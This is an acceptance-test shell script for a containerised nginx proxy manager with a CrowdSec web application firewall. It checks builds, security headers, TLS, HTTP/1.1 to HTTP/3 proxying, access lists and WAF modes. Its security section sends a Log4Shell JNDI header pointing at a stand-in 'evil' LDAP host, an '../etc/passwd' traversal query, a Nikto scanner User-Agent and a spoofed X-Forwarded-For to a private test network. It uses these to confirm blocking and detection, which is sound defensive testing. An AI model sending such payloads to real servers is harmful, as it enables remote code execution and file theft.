#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/../.."
source image/versions.env
export PUID=${PUID:-$(id -u)} PGID=${PGID:-$(id -g)}
image=ghcr.io/evanlin1704/menshen:dev
logs=${LOG_DIR:-/tmp/npc-t14-acceptance}
mkdir -p "$logs" "$logs/trivy-cache" data
logs=$(realpath "$logs")
compose=(docker compose -f compose.yaml -f compose.dev.yaml)
helper="npc-t22-upstream-$$"
helper_started=0
api_tmp=$(mktemp -d /tmp/npc-t14-api-XXXXXX)
chmod 700 "$api_tmp"
security_network=""
security_cid=""
cleanup() {
    if [[ -n $security_network ]]; then
        docker network disconnect "$security_network" "$security_cid" >/dev/null 2>&1 || true
        docker network rm "$security_network" >/dev/null 2>&1 || true
    fi
    rm -rf "$api_tmp"
    if (( helper_started )); then docker rm -f "$helper" > "$logs/helper-cleanup.log" 2>&1 || true; fi
    "${compose[@]}" down > "$logs/down.log" 2>&1
}
trap cleanup EXIT
python3 image/scripts/inventory.py --check
python3 - <<'PY'
import pathlib, re, shlex
pins = dict(line.split('=', 1) for line in pathlib.Path('image/versions.env').read_text().splitlines() if line and not line.startswith('#'))
dockerfile = pathlib.Path('image/Dockerfile').read_text()
assert re.search(r'^ARG BUN_IMAGE=(.*)$', dockerfile, re.M)[1] == shlex.split(pins['BUN_IMAGE'])[0]
PY
"${compose[@]}" config --format json > "$logs/compose.json"
python3 - "$logs/compose.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1]))['services']['npc']
assert sorted(str(p['published']) for p in s['ports']) == ['18080', '18081', '18443', '18443']
assert s['read_only'] and s['cap_drop'] == ['ALL']
PY
if [[ ${SKIP_BUILD:-0} != 1 ]]; then
    "${compose[@]}" build > "$logs/build.log" 2>&1
fi
docker build -f image/Dockerfile --target npc-build -t npc-t03-probe:local . > "$logs/probe-build.log" 2>&1
probe_cid=$(docker create npc-t03-probe:local)
docker cp "$probe_cid:/out/runtime-probe" "$logs/runtime-probe"
docker rm "$probe_cid" > /dev/null
docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges \
    --tmpfs /data:mode=1777 --tmpfs /run:mode=1777 --tmpfs /tmp:mode=1777 \
    -v "$logs/runtime-probe:/probe:ro" --entrypoint /probe "$image" > "$logs/runtime-probe.txt" 2>&1
grep -Eq 'S3 PASS' "$logs/runtime-probe.txt"
grep -Eq 'RELOAD PASS' "$logs/runtime-probe.txt"
grep -Eq 'BOOTSTRAP PASS' "$logs/runtime-probe.txt"
for probe in runtime rejection; do
    docker run --rm --user "$PUID:$PGID" -v "$logs:/evidence" --entrypoint /usr/local/bin/bun npc-t03-probe:local \
        build --compile --target=bun-linux-x64-musl --minify \
        --compile-executable-path=/tmp/bun-musl/bun-linux-x64-musl/bun \
        "/build/server/src/nginx/probes/$probe.ts" --outfile "/evidence/nginx-$probe-probe" \
        > "$logs/nginx-$probe-build.txt" 2>&1
done
docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges \
    --tmpfs /data:mode=1777 --tmpfs /run:mode=1777 --tmpfs /tmp:mode=1777 \
    -v "$logs/nginx-runtime-probe:/probe:ro" --entrypoint /probe "$image" > "$logs/engine-probe.txt" 2>&1
grep -Eq 'ENGINE PASS' "$logs/engine-probe.txt"
cat "$logs/engine-probe.txt"
"${compose[@]}" up -d > "$logs/up.log" 2>&1
curl_probe() { docker run --rm --network host "$CURL_IMAGE" curl --max-time 15 "$@"; }
curl_probe --version > "$logs/curl-version.txt"
grep -Eq 'HTTP2.*HTTP3' "$logs/curl-version.txt"
ready=0
for _ in {1..20}; do
    if curl_probe -fsS http://127.0.0.1:18081/healthz > "$logs/healthz.json" 2> /dev/null && \
        bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h = HealthzSchema.parse(await Bun.stdin.json()); if (!h.nginx?.running || !h.inventory?.bun) process.exit(1);' < "$logs/healthz.json"; then ready=1; break; fi
    sleep 1
done
if (( ! ready )); then
    "${compose[@]}" ps > "$logs/ps-not-ready.txt" 2>&1 || true
    "${compose[@]}" logs --no-color > "$logs/container-not-ready.log" 2>&1 || true
    echo 'healthz on 127.0.0.1:18081 did not become valid within 20 s; last container log lines:' >&2
    tail -n 20 "$logs/container-not-ready.log" >&2
    exit 1
fi
bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h = HealthzSchema.parse(await Bun.stdin.json()); if (!h.nginx?.running || !h.inventory?.bun) process.exit(1); console.log(JSON.stringify(h));' < "$logs/healthz.json"
csrf=""
api() {
    local method=$1 path=$2 body=${3:-}
    local args=(-sS --fail-with-body -X "$method" -b /api/cookies -c /api/cookies -H "X-CSRF-Token: $csrf")
    if [[ -n $body ]]; then
        printf '%s' "$body" > "$api_tmp/body.json"
        args+=(-H 'Content-Type: application/json' --data-binary @/api/body.json)
    fi
    docker run --rm --network host --user "$PUID:$PGID" -v "$api_tmp:/api" "$CURL_IMAGE" \
        curl --max-time 30 "${args[@]}" "http://127.0.0.1:18081/api/v1$path"
}
required=$(api GET /setup/status | bun -e 'import {SetupStatusSchema} from "./shared/src/index.ts"; console.log(SetupStatusSchema.parse(await Bun.stdin.json()).required)')
if [[ $required == true ]]; then
    api POST /setup '{"email":"acceptance@example.test","name":"Acceptance","password":"npc-acceptance-password-123"}' > "$api_tmp/session.json"
else
    api POST /auth/login '{"email":"acceptance@example.test","password":"npc-acceptance-password-123"}' > "$api_tmp/session.json"
fi
csrf=$(api GET /session | bun -e 'import {SessionInfoSchema} from "./shared/src/index.ts"; process.stdout.write(SessionInfoSchema.parse(await Bun.stdin.json()).csrfToken)')
api GET /session | bun -e 'import {SessionInfoSchema} from "./shared/src/index.ts"; const s=SessionInfoSchema.parse(await Bun.stdin.json()); if(s.user.role!=="admin"||s.totpEnabled) process.exit(1); console.log("API AUTH PASS: setup/login, session and CSRF")'
curl_probe -sI http://127.0.0.1:18081/ > "$logs/admin-headers.txt"
curl_probe -fsS -H 'X-Request-Id: acceptance-t03' http://127.0.0.1:18081/a/client/route > "$logs/admin-page.html"
grep -Eqi "^content-security-policy: default-src 'self'; script-src 'self'; style-src 'self' 'nonce-" "$logs/admin-headers.txt"
grep -Eqi '^cache-control: no-store' "$logs/admin-headers.txt"
grep -Eqi '^x-content-type-options: nosniff' "$logs/admin-headers.txt"
grep -Eqi '^x-frame-options: DENY' "$logs/admin-headers.txt"
grep -Eqi '^referrer-policy: strict-origin-when-cross-origin' "$logs/admin-headers.txt"
grep -Eqi '^permissions-policy: camera=\(\), microphone=\(\), geolocation=\(\)' "$logs/admin-headers.txt"
grep -Eq '<app-root' "$logs/admin-page.html"
! grep -Eq '__NPC_CSP_NONCE__' "$logs/admin-page.html"
asset=$(python3 - "$logs/admin-page.html" <<'PYASSET'
import re, sys
html = open(sys.argv[1]).read()
asset = re.search(r'(?:src|href)="([^"/]+-[A-Za-z0-9_-]{8,}\.(?:js|css))"', html)
assert asset, 'Hashed Angular asset missing'
print(asset[1])
PYASSET
)
curl_probe -fsSI "http://127.0.0.1:18081/$asset" > "$logs/asset-headers.txt"
grep -Eqi '^cache-control: public, max-age=31536000, immutable' "$logs/asset-headers.txt"
curl_probe -fsS -D - -H 'Accept: text/html' http://127.0.0.1:18081/hosts/proxy/new > "$logs/deep-link.txt"
grep -Eq '<app-root' "$logs/deep-link.txt"
grep -Eqi "^content-security-policy: .*base-uri 'self'" "$logs/deep-link.txt"
echo 'UI PASS: Angular index, nonce CSP, security headers, immutable hashed asset and deep-link index'
python3 - <<'PY'
from pathlib import Path
from stat import S_IMODE
assert S_IMODE(Path('data/certs/bootstrap/key.pem').stat().st_mode) == 0o600
PY
closed=0
curl_probe -sS -H 'Host: unknown.test' http://127.0.0.1:18080/ > "$logs/unknown-http.txt" 2>&1 || closed=$?
[[ $closed == 52 || $closed == 56 ]]
curl_probe -sS -o /dev/null -w '%{http_code}' http://127.0.0.1:18080/.well-known/acme-challenge/x > "$logs/acme.txt"
[[ $(cat "$logs/acme.txt") == 404 ]]
rejected=0
curl_probe -sk --resolve unknown.test:18443:127.0.0.1 https://unknown.test:18443/ > "$logs/unknown-sni.txt" 2>&1 || rejected=$?
[[ $rejected == 35 ]]
printf 'DEFAULT PASS: HTTP curl exit %s; ACME 404; unknown SNI curl exit %s\n' "$closed" "$rejected"

mkdir -p "$logs/upstream" "$logs/helper"
printf 'npc-acceptance-upstream\n' > "$logs/upstream/index.html"
httpd=$(bun server/src/nginx/probes/httpd.ts "$logs/helper")
helper_network=$(docker inspect "$("${compose[@]}" ps -q npc)" --format '{{range $n, $v := .NetworkSettings.Networks}}{{$n}}{{end}}')
docker run -d --name "$helper" --network "$helper_network" --user "$PUID:$PGID" --read-only --cap-drop ALL \
    --security-opt no-new-privileges -v "$logs/upstream:/www:ro" \
    -v "$httpd:/usr/local/bin/busybox:ro" "$ALPINE_IMAGE" \
    /usr/local/bin/busybox httpd -f -p 18099 -h /www > "$logs/helper.txt"
helper_started=1
helper_ip=$(docker inspect "$helper" --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}')
docker run --rm --network "$helper_network" "$CURL_IMAGE" curl --max-time 15 -fsS "http://$helper_ip:18099/" > "$logs/upstream-ready.txt"
cmp "$logs/upstream/index.html" "$logs/upstream-ready.txt"
find_id() {
    local collection=$1 name=$2
    api GET "/$collection?perPage=200" | bun -e '
      import {z} from "./shared/src/index.ts";
      const page=z.object({items:z.array(z.object({id:z.number(),name:z.string().optional(),domainNames:z.array(z.string()).optional()}))}).parse(await Bun.stdin.json());
      const item=page.items.find(item=>item.name===process.argv[1]||item.domainNames?.[0]===process.argv[1]);
      if(item)process.stdout.write(String(item.id));' "$name"
}
upsert() {
    local collection=$1 name=$2 body=$3 existing
    existing=$(find_id "$collection" "$name")
    if [[ -n $existing ]]; then api PATCH "/$collection/$existing" "$body"; else api POST "/$collection" "$body"; fi
}
upsert access-lists 'Acceptance bcrypt' '{"name":"Acceptance bcrypt","satisfyAny":false,"passAuth":false,"auth":[{"username":"tester","password":"acceptance-password-123"}],"clients":[]}' > "$logs/api-access-auth.json"
upsert access-lists 'Acceptance CIDR deny' '{"name":"Acceptance CIDR deny","satisfyAny":false,"passAuth":false,"auth":[],"clients":[{"address":"0.0.0.0/0","directive":"deny"}]}' > "$logs/api-access-deny.json"
cert_id=$(find_id certificates 'Acceptance TLS')
if [[ -z $cert_id ]]; then
    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes \
        -keyout "$api_tmp/key.pem" -out "$api_tmp/certificate.pem" -days 365 \
        -subj /CN=acceptance.test -addext subjectAltName=DNS:acceptance.test \
        -addext basicConstraints=critical,CA:FALSE > "$api_tmp/openssl.txt" 2>&1
    cert_body=$(bun -e 'console.log(JSON.stringify({provider:"custom",name:"Acceptance TLS",certificatePem:await Bun.file(process.argv[1]+"/certificate.pem").text(),privateKeyPem:await Bun.file(process.argv[1]+"/key.pem").text()}))' "$api_tmp")
    api POST /certificates "$cert_body" > "$logs/api-certificate.json"
    unset cert_body
    cert_id=$(bun -e 'import {CertificateMutationResponseSchema} from "./shared/src/index.ts"; const r=CertificateMutationResponseSchema.parse(await Bun.stdin.json()); if(r.item.status!=="issued")process.exit(1); console.log(r.item.id)' < "$logs/api-certificate.json")
fi
api PATCH /settings '{"nginx":{"defaultSite":{"mode":"close_444"},"publicHttpsPort":18443}}' > "$logs/api-settings.json"
auth_id=$(bun -e 'import {AccessListMutationResponseSchema} from "./shared/src/index.ts"; console.log(AccessListMutationResponseSchema.parse(await Bun.stdin.json()).item.id)' < "$logs/api-access-auth.json")
deny_id=$(bun -e 'import {AccessListMutationResponseSchema} from "./shared/src/index.ts"; console.log(AccessListMutationResponseSchema.parse(await Bun.stdin.json()).item.id)' < "$logs/api-access-deny.json")
for name in acceptance.test auth.acceptance.test denied.acceptance.test; do
    list=null
    if [[ $name == auth.acceptance.test ]]; then list=$auth_id; fi
    if [[ $name == denied.acceptance.test ]]; then list=$deny_id; fi
    host_body=$(bun -e 'console.log(JSON.stringify({domainNames:[process.argv[1]],forwardScheme:"http",forwardHost:process.argv[4],forwardPort:18099,certificateId:Number(process.argv[2]),sslForced:false,http3:true,hstsEnabled:false,hstsSubdomains:false,allowWebsocketUpgrade:true,blockExploits:false,cachingEnabled:false,accessListId:JSON.parse(process.argv[3]),advancedConfig:"",enabled:true,locations:[]}))' "$name" "$cert_id" "$list" "$helper_ip")
    upsert proxy-hosts "$name" "$host_body" > "$logs/api-host-$name.json"
    bun -e 'import {ProxyHostMutationResponseSchema} from "./shared/src/index.ts"; const r=ProxyHostMutationResponseSchema.parse(await Bun.stdin.json()); if(!["applied","unchanged"].includes(r.apply.status)) throw new Error(JSON.stringify(r.apply)); console.log("API HOST PASS: "+r.item.domainNames[0]+" "+r.apply.status)' < "$logs/api-host-$name.json"
done
host_id=$(find_id proxy-hosts acceptance.test)
host_body=$(bun -e 'import {ProxyHostInputSchema} from "./shared/src/index.ts"; const r=await Bun.stdin.json(); const {id,ownerUserId,createdAt,updatedAt,...input}=r.item; input.forwardPort=18098; console.log(JSON.stringify(ProxyHostInputSchema.parse(input)))' < "$logs/api-host-acceptance.test.json")
api PATCH "/proxy-hosts/$host_id" "$host_body" > "$logs/api-host-changed.json"
host_body=$(bun -e 'import {ProxyHostInputSchema} from "./shared/src/index.ts"; const r=await Bun.stdin.json(); const {id,ownerUserId,createdAt,updatedAt,...input}=r.item; console.log(JSON.stringify(ProxyHostInputSchema.parse(input)))' < "$logs/api-host-acceptance.test.json")
api PATCH "/proxy-hosts/$host_id" "$host_body" > "$logs/api-host-applied.json"
bun -e 'import {ProxyHostMutationResponseSchema} from "./shared/src/index.ts"; if(ProxyHostMutationResponseSchema.parse(await Bun.stdin.json()).apply.status!=="applied")process.exit(1)' < "$logs/api-host-applied.json"
site=(--resolve acceptance.test:18443:127.0.0.1 https://acceptance.test:18443/)
ready=0
for _ in {1..20}; do
    if curl_probe -fsk "${site[@]}" > "$logs/page.html" 2>/dev/null && cmp -s "$logs/upstream/index.html" "$logs/page.html"; then ready=1; break; fi
    sleep 1
done
if (( ! ready )); then "${compose[@]}" logs --no-color >&2; exit 1; fi
curl_probe -skv "${site[@]}" -o /dev/null > "$logs/tls-subject.txt" 2>&1
grep -Eq 'subject: CN=acceptance.test' "$logs/tls-subject.txt"
curl_probe -sk --http3-only -D - "${site[@]}" > "$logs/http3.txt"
curl_probe -sk --http2 -D - "${site[@]}" > "$logs/http2.txt"
curl_probe -s --http1.1 -D - -H 'Host: acceptance.test' http://127.0.0.1:18080/ > "$logs/http1.txt"
curl_probe -skI "${site[@]}" > "$logs/headers.txt"
for protocol in 1 2 3; do
    grep -Eq '^HTTP/.* 200' "$logs/http$protocol.txt"
    grep -Eq '^npc-acceptance-upstream' "$logs/http$protocol.txt"
done
grep -Eq '^HTTP/3 200' "$logs/http3.txt"
grep -Eq '^HTTP/2 200' "$logs/http2.txt"
grep -Eq '^HTTP/1.1 200' "$logs/http1.txt"
grep -Eqi '^alt-svc: h3=":18443"' "$logs/headers.txt"
! grep -Eqi '^server:' "$logs"/{http1,http2,http3,headers}.txt
grep -Eqi '^x-content-type-options: nosniff' "$logs/headers.txt"
grep -Eqi '^referrer-policy: strict-origin-when-cross-origin' "$logs/headers.txt"
grep -Eqi '^x-frame-options: DENY' "$logs/headers.txt"
for protocol in 1.2 1.3; do
    curl_probe -skI --tlsv"$protocol" --tls-max "$protocol" "${site[@]}" > "$logs/tls-$protocol.txt"
    grep -Eq '^HTTP/.* 200' "$logs/tls-$protocol.txt"
done
curl_probe -s -H 'Host: auth.acceptance.test' -o /dev/null -w '%{http_code}' http://127.0.0.1:18080/ > "$logs/auth-401.txt"
[[ $(cat "$logs/auth-401.txt") == 401 ]]
curl_probe -fsS -H 'Host: auth.acceptance.test' -u tester:acceptance-password-123 http://127.0.0.1:18080/ > "$logs/auth-200.txt"
cmp "$logs/upstream/index.html" "$logs/auth-200.txt"
curl_probe -s -H 'Host: denied.acceptance.test' -o /dev/null -w '%{http_code}' http://127.0.0.1:18080/ > "$logs/cidr-403.txt"
[[ $(cat "$logs/cidr-403.txt") == 403 ]]
echo 'HOST PASS: HTTP/1.1, HTTP/2, HTTP/3 200 with upstream body; bcrypt 401/200; CIDR 403'
cscli() { "${compose[@]}" exec -T npc /usr/local/bin/cscli -c /data/crowdsec/config.yaml -o json "$@"; }
cscli lapi status > "$logs/security-lapi.txt" 2>&1
cscli bouncers list > "$logs/security-bouncers.json"
bun -e 'const rows=await Bun.stdin.json(); if(!rows.some(x=>x.name==="npc-nginx"&&!x.revoked))throw Error("Missing bouncer")' < "$logs/security-bouncers.json"
curl_probe -fsS http://127.0.0.1:18081/healthz > "$logs/security-healthz.json"
bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h=HealthzSchema.parse(await Bun.stdin.json()); if(!h.crowdsec?.running||!h.crowdsec.lapi)throw Error("CrowdSec not healthy")' < "$logs/security-healthz.json"
security_network="npc-t22-security-$$"
security_cid=$("${compose[@]}" ps -q npc)
docker network create --subnet 198.18.22.0/24 "$security_network" > "$logs/security-network.txt"
docker network connect --ip 198.18.22.2 "$security_network" "$security_cid"
security_curl() { docker run --rm --network "$security_network" --ip 198.18.22.7 "$CURL_IMAGE" curl --noproxy '*' --max-time 15 -sS -H 'Host: acceptance.test' "$@"; }
security_mode() {
    local body
    body=$(printf '%s' "$host_body" | bun -e 'const input=await Bun.stdin.json(); input.wafMode=process.argv[1]; console.log(JSON.stringify(input))' "$1")
    api PATCH "/proxy-hosts/$host_id" "$body" > "$logs/security-mode-$1.json"
    bun -e 'const r=await Bun.stdin.json(); if(!["applied","unchanged"].includes(r.apply.status))throw Error(JSON.stringify(r.apply))' < "$logs/security-mode-$1.json"
}
security_mode block
security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-block-jndi.txt"
security_curl -D - 'http://198.18.22.2:80/?file=../../../../etc/passwd' > "$logs/security-block-traversal.txt"
for payload in jndi traversal; do
    grep -Eq '^HTTP/.* 403' "$logs/security-block-$payload.txt"
    grep -Fq 'Access blocked' "$logs/security-block-$payload.txt"
done
api POST "/proxy-hosts/$host_id/waf-exclusions" '{"kind":"path","value":"/","note":"Acceptance temporary exclusion"}' > "$logs/security-exclusion-create.json"
security_exclusion=$(bun -e 'import {WafExclusionMutationResponseSchema} from "./shared/src/index.ts"; const r=WafExclusionMutationResponseSchema.parse(await Bun.stdin.json());if(r.apply.status!=="applied")throw Error(JSON.stringify(r));console.log(r.item.id)' < "$logs/security-exclusion-create.json")
security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-exclusion-pass.txt"
grep -Eq '^HTTP/.* 200' "$logs/security-exclusion-pass.txt"
api DELETE "/proxy-hosts/$host_id/waf-exclusions/$security_exclusion" > "$logs/security-exclusion-delete.json"
bun -e 'import {DeleteMutationResponseSchema} from "./shared/src/index.ts"; const r=DeleteMutationResponseSchema.parse(await Bun.stdin.json());if(r.apply.status!=="applied")throw Error(JSON.stringify(r))' < "$logs/security-exclusion-delete.json"
security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-exclusion-block.txt"
grep -Eq '^HTTP/.* 403' "$logs/security-exclusion-block.txt"
security_mode detect
cscli alerts list --limit 0 > "$logs/security-alerts-before-detect.json"
security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-detect.txt"
grep -Eq '^HTTP/.* 200' "$logs/security-detect.txt"
for _ in {1..15}; do
    cscli alerts list --limit 0 > "$logs/security-alerts-detect.json"
    if bun -e 'const before=await Bun.file(process.argv[1]).json();const after=await Bun.stdin.json();if(!after.some(a=>a.kind==="waf"&&!before.some(b=>b.id===a.id)))process.exit(1)' "$logs/security-alerts-before-detect.json" < "$logs/security-alerts-detect.json"; then break; fi
    sleep 1
done
bun -e 'const before=await Bun.file(process.argv[1]).json();const after=await Bun.stdin.json();if(!after.some(a=>a.kind==="waf"&&!before.some(b=>b.id===a.id)))throw Error("Detect produced no new WAF alert")' "$logs/security-alerts-before-detect.json" < "$logs/security-alerts-detect.json"
security_mode off
sleep 2
cscli alerts list --limit 0 > "$logs/security-alerts-before-off.json"
security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-off.txt"
grep -Eq '^HTTP/.* 200' "$logs/security-off.txt"
sleep 2
cscli alerts list --limit 0 > "$logs/security-alerts-off.json"
bun -e 'const before=await Bun.file(process.argv[1]).json(); const after=await Bun.stdin.json(); if(after.length!==before.length)throw Error("Off produced an alert")' "$logs/security-alerts-before-off.json" < "$logs/security-alerts-off.json"
cscli decisions add -i 198.51.100.7 -d 2m > "$logs/security-add-xff.txt" 2>&1
sleep 11
security_curl -H 'X-Forwarded-For: 198.51.100.7' -D - 'http://198.18.22.2:80/?npc-source=t22' > "$logs/security-xff.txt"
grep -Eq '^HTTP/.* 200' "$logs/security-xff.txt"
"${compose[@]}" logs --no-color > "$logs/security-source.log"
security_source=$(python3 - "$logs/security-source.log" <<'PYSEC'
import json, sys, ipaddress
records=[]
for line in open(sys.argv[1]):
    if '| {' not in line: continue
    row=json.loads(line[line.index('{'):])
    if row.get('request_uri')=='/?npc-source=t22': records.append(row)
source=records[-1]['remote_addr']
assert ipaddress.ip_address(source) in ipaddress.ip_network('198.18.22.0/24')
print(source)
PYSEC
)
security_decision_body=$(bun -e 'console.log(JSON.stringify({value:process.argv[1],duration:"2m",type:"ban",reason:"Acceptance API decision"}))' "$security_source")
api POST /security/decisions "$security_decision_body" > "$logs/security-add-source.json"
security_decision_id=$(bun -e 'import {DecisionSchema} from "./shared/src/index.ts"; console.log(DecisionSchema.parse(await Bun.stdin.json()).id)' < "$logs/security-add-source.json")
for _ in {1..15}; do
    security_curl -D - http://198.18.22.2:80/ > "$logs/security-ban.txt"
    if grep -Eq '^HTTP/.* 403' "$logs/security-ban.txt"; then break; fi
    sleep 1
done
grep -Eq '^HTTP/.* 403' "$logs/security-ban.txt"
grep -Fq 'Access blocked' "$logs/security-ban.txt"
api DELETE "/security/decisions/$security_decision_id" > "$logs/security-delete-source.txt"
cscli decisions delete -i 198.51.100.7 > "$logs/security-delete-xff.txt" 2>&1
for _ in {1..15}; do
    security_curl -D - http://198.18.22.2:80/ > "$logs/security-unban.txt"
    if grep -Eq '^HTTP/.* 200' "$logs/security-unban.txt"; then break; fi
    sleep 1
done
grep -Eq '^HTTP/.* 200' "$logs/security-unban.txt"
: > "$logs/security-bad-ua.txt"
for _ in 1 2 3; do security_curl -D - -A 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)' http://198.18.22.2:80/ >> "$logs/security-bad-ua.txt"; done
for _ in {1..30}; do
    cscli decisions list > "$logs/security-decisions-bad-ua.json"
    if bun -e 'const rows=await Bun.stdin.json(); if(!(rows??[]).some(a=>(a.decisions??[]).some(d=>d.value===process.argv[1]&&d.scenario==="crowdsecurity/http-bad-user-agent")))process.exit(1)' "$security_source" < "$logs/security-decisions-bad-ua.json"; then break; fi
    sleep 1
done
bun -e 'const rows=await Bun.stdin.json(); if(!(rows??[]).some(a=>(a.decisions??[]).some(d=>d.value===process.argv[1]&&d.scenario==="crowdsecurity/http-bad-user-agent")))throw Error("No scenario ban for the scanner User-Agent: the parser chain is broken")' "$security_source" < "$logs/security-decisions-bad-ua.json"
for _ in {1..15}; do
    security_curl -D - http://198.18.22.2:80/ > "$logs/security-bad-ua-ban.txt"
    if grep -Eq '^HTTP/.* 403' "$logs/security-bad-ua-ban.txt"; then break; fi
    sleep 1
done
grep -Eq '^HTTP/.* 403' "$logs/security-bad-ua-ban.txt"
cscli decisions delete -i "$security_source" > "$logs/security-bad-ua-delete.txt" 2>&1
for _ in {1..15}; do
    security_curl -D - http://198.18.22.2:80/ > "$logs/security-bad-ua-unban.txt"
    if grep -Eq '^HTTP/.* 200' "$logs/security-bad-ua-unban.txt"; then break; fi
    sleep 1
done
grep -Eq '^HTTP/.* 200' "$logs/security-bad-ua-unban.txt"
security_mode block
: > "$logs/security-appsec-scenario.txt"
for path in {1..11}; do security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' "http://198.18.22.2:80/probe-$path" >> "$logs/security-appsec-scenario.txt"; done
for _ in {1..30}; do
    cscli decisions list > "$logs/security-decisions-appsec-scenario.json"
    if bun -e 'const rows=await Bun.stdin.json(); if(!(rows??[]).some(a=>(a.decisions??[]).some(d=>d.value===process.argv[1]&&d.scenario==="npc/waf-probing")))process.exit(1)' "$security_source" < "$logs/security-decisions-appsec-scenario.json"; then break; fi
    sleep 1
done
bun -e 'const rows=await Bun.stdin.json(); if(!(rows??[]).some(a=>(a.decisions??[]).some(d=>d.value===process.argv[1]&&d.scenario==="npc/waf-probing")))throw Error("No npc/waf-probing ban after in-band blocks on 11 addresses: AppSec events do not reach the scenarios")' "$security_source" < "$logs/security-decisions-appsec-scenario.json"
cscli decisions delete -i "$security_source" > "$logs/security-appsec-scenario-delete.txt" 2>&1
for _ in {1..15}; do
    security_curl -D - http://198.18.22.2:80/ > "$logs/security-appsec-scenario-unban.txt"
    if grep -Eq '^HTTP/.* 200' "$logs/security-appsec-scenario-unban.txt"; then break; fi
    sleep 1
done
grep -Eq '^HTTP/.* 200' "$logs/security-appsec-scenario-unban.txt"
security_allowlist_body=$(bun -e 'console.log(JSON.stringify({value:process.argv[1],expiresAt:null,note:"Acceptance API allowlist"}))' "$security_source")
api POST /security/allowlists/npc-private/entries "$security_allowlist_body" > "$logs/security-allowlist-create.json"
bun -e 'import {AllowlistEntrySchema} from "./shared/src/index.ts";AllowlistEntrySchema.parse(await Bun.stdin.json())' < "$logs/security-allowlist-create.json"
for _ in {1..35}; do
    security_curl -D - -H 'X-Api-Version: ${jndi:ldap://evil/x}' http://198.18.22.2:80/ > "$logs/security-allowlist-pass.txt"
    if grep -Eq '^HTTP/.* 200' "$logs/security-allowlist-pass.txt"; then break; fi
    sleep 2
done
grep -Eq '^HTTP/.* 200' "$logs/security-allowlist-pass.txt"
api DELETE "/security/allowlists/npc-private/entries/$security_source" > "$logs/security-allowlist-delete.txt"
security_mode off
api GET /security/hub > "$logs/security-hub.json"
bun -e 'import {HubStatusSchema} from "./shared/src/index.ts";const h=HubStatusSchema.parse(await Bun.stdin.json());for(const name of ["nginx","base-http-scenarios","http-cve","appsec-virtual-patching","appsec-generic-rules","appsec-crs"])if(!h.items.some(i=>i.type==="collections"&&i.name===`crowdsecurity/${name}`))throw Error("Missing seed collection")' < "$logs/security-hub.json"
api GET /security/status > "$logs/security-status.json"
bun -e 'import {SecurityStatusSchema} from "./shared/src/index.ts";const s=SecurityStatusSchema.parse(await Bun.stdin.json());if(!s.running||!s.lapi||s.hosts.off<1||s.activeDecisions<0||s.alertsLast24h<1||typeof s.geoip.available!=="boolean")throw Error("Invalid security status")' < "$logs/security-status.json"
api GET /nginx/generations > "$logs/security-generations.json"
security_gen=$(bun -e 'console.log((await Bun.stdin.json()).items.find(g=>g.status==="applied").id)' < "$logs/security-generations.json")
api GET "/nginx/generations/$security_gen/files" > "$logs/security-generation-files.json"
! grep -Fq 'API_KEY=' "$logs/security-generation-files.json"
docker cp "$security_cid:/data/crowdsec/appsec-configs/npc-main.yaml" "$logs/security-appsec-off.yaml"
docker network disconnect "$security_network" "$security_cid"
docker network rm "$security_network" > /dev/null
security_network=""
echo "SECURITY PASS: LAPI; registered bouncer; healthz; block JNDI/traversal 403 + ban page; API exclusion 403/200/403; detect 200 + alert; off 200 + no alert; spoofed XFF ignored; scanner User-Agent -> http-bad-user-agent scenario ban 403 / delete 200; in-band blocks on 11 addresses -> npc/waf-probing scenario ban / delete 200; API real source $security_source ban/unban 403/200; API allowlist payload 200; hub seed; status counts + GeoIP metadata; key redacted"
broken_body=$(printf '%s' "$host_body" | bun -e 'const input=await Bun.stdin.json(); input.advancedConfig="npc_deliberately_invalid_directive on;"; console.log(JSON.stringify(input))')
api PATCH "/proxy-hosts/$host_id" "$broken_body" > "$logs/api-advanced-rejected.json"
bun -e 'import {ProxyHostMutationResponseSchema} from "./shared/src/index.ts"; const r=ProxyHostMutationResponseSchema.parse(await Bun.stdin.json()); if(r.apply.status!=="failed"||r.apply.error!=="nginx_rejected"||!r.apply.nginxTestOutput?.includes("unknown directive"))throw new Error("Expected API nginx rejection"); console.log("API REJECTION PASS: stored mutation, nginx_rejected and nginx -t output")' < "$logs/api-advanced-rejected.json"
curl_probe -fsk --http3-only "${site[@]}" > "$logs/after-api-rejection.txt"
cmp "$logs/upstream/index.html" "$logs/after-api-rejection.txt"
api PATCH "/proxy-hosts/$host_id" "$host_body" > "$logs/api-host-restored.json"
cid=$("${compose[@]}" ps -q npc)
curl_probe -fsS http://127.0.0.1:18081/healthz > "$logs/healthz-seeded.json"
probe_pid=$(bun -e 'import {HealthzSchema} from "./shared/src/index.ts"; const h = HealthzSchema.parse(await Bun.stdin.json()); if (!h.nginx?.pid) process.exit(1); console.log(h.nginx.pid);' < "$logs/healthz-seeded.json")
docker run --rm --pid "container:$cid" --user "$PUID:$PGID" --read-only --cap-drop ALL \
    --security-opt no-new-privileges --add-host host.docker.internal:host-gateway \
    --tmpfs /run:mode=1777 --tmpfs /tmp:mode=1777 -e NPC_PROBE_PID="$probe_pid" \
    -v "$PWD/data:/data" -v "$logs/nginx-rejection-probe:/probe:ro" \
    --entrypoint /probe "$image" > "$logs/advanced-rejected.txt" 2>&1
cat "$logs/advanced-rejected.txt"
grep -Eq 'REJECTION PASS' "$logs/advanced-rejected.txt"
curl_probe -fsk --http3-only "${site[@]}" > "$logs/after-rejection.txt"
